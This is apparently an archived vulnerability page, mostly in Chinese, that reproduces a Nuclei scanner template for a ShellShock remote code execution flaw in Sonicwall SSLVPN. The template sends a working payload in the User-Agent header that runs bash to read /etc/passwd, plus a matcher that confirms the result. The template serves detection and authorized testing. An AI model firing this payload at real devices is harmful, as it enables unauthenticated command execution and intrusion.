---
title: 'sonicwall-sslvpn-shellshock: Sonicwall SSLVPN - Remote Code Execution (ShellShock)'
cve: ''
severity: 高危
type: ''
vendor: sonicwall
product: Sonicwall SSLVPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sonicwall-sslvpn-shellshock.yaml
biupoc_url: https://poc.biu.life/ti/rhUqSHQv3wbfy5DvhaqM-e-ltoUJ9CmXh2Xw11FuBMINrYpqU3C6jbHgFBVdOU7hloUSIV4GJH94X5hxmtz6hLcdbzkHoovPwRr19UNu4gng0xVEK5HpWkYDlBNBttZg
references:
- https://www.invicti.com/web-application-vulnerabilities/sonicwall-ssl-vpn-8-0-0-0-rce-via-shellshock-exploit
- https://github.com/Al1ex/SonicWall
- https://beaglesecurity.com/blog/vulnerability/sonicwall-ssl-vpn-shellshock-rce.html
- https://www.exploit-db.com/exploits/49499
- https://darrenmartynie.wordpress.com/2021/01/24/visualdoor-sonicwall-ssl-vpn-exploit/
- https://github.com/darrenmartyn/visualdoor
- https://www.sonicwall.com/support/knowledge-base/what-is-shellshock/kA1VN0000000LHS0A2
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Sonicwall_SSLVPN_ShellShock_RCE.json
---

# sonicwall-sslvpn-shellshock: Sonicwall SSLVPN - Remote Code Execution (ShellShock)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rhUqSHQv3wbfy5DvhaqM-e-ltoUJ9CmXh2Xw11FuBMINrYpqU3C6jbHgFBVdOU7hloUSIV4GJH94X5hxmtz6hLcdbzkHoovPwRr19UNu4gng0xVEK5HpWkYDlBNBttZg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sonicwall SSLVPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sonicwall SSLVPN contains a 'ShellShock' vulnerability which allows remote unauthenticated attackers to execute arbitrary commands.

## PoC

```yaml
id: sonicwall-sslvpn-shellshock

info:
  name: Sonicwall SSLVPN - Remote Code Execution (ShellShock)
  author: PR3R00T
  severity: critical
  description: |
    Sonicwall SSLVPN contains a 'ShellShock' vulnerability which allows remote unauthenticated attackers to execute arbitrary commands.
  reference:
    - https://twitter.com/chybeta/status/1353974652540882944
    - https://darrenmartyn.ie/2021/01/24/visualdoor-sonicwall-ssl-vpn-exploit/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 1
  tags: shellshock,sonicwall,rce,vpn,vuln

http:
  - raw:
      - |
        GET /cgi-bin/jarrewrite.sh HTTP/1.1
        Host: {{Hostname}}
        User-Agent: "() { :; }; echo ; /bin/bash -c 'cat /etc/passwd'"
        Accept: */*

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008561b3a838b257c2fe9050622416724099868c1aa762df6aa064ed49e572247d0220126710c4cb9ed25ffef79d6896df61e68f3e770c3707be07e8b9900be6648241:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sonicwall-sslvpn-shellshock-sonicwall-sslvpn-remote-code-execution-shellshock.yaml`](../../pocs/2025/2025_sonicwall-sslvpn-shellshock-sonicwall-sslvpn-remote-code-execution-shellshock.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sonicwall-sslvpn-shellshock.yaml
- https://www.invicti.com/web-application-vulnerabilities/sonicwall-ssl-vpn-8-0-0-0-rce-via-shellshock-exploit
- https://github.com/Al1ex/SonicWall
- https://beaglesecurity.com/blog/vulnerability/sonicwall-ssl-vpn-shellshock-rce.html
- https://www.exploit-db.com/exploits/49499
- https://darrenmartynie.wordpress.com/2021/01/24/visualdoor-sonicwall-ssl-vpn-exploit/
- https://github.com/darrenmartyn/visualdoor
- https://www.sonicwall.com/support/knowledge-base/what-is-shellshock/kA1VN0000000LHS0A2
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/Sonicwall_SSLVPN_ShellShock_RCE.json
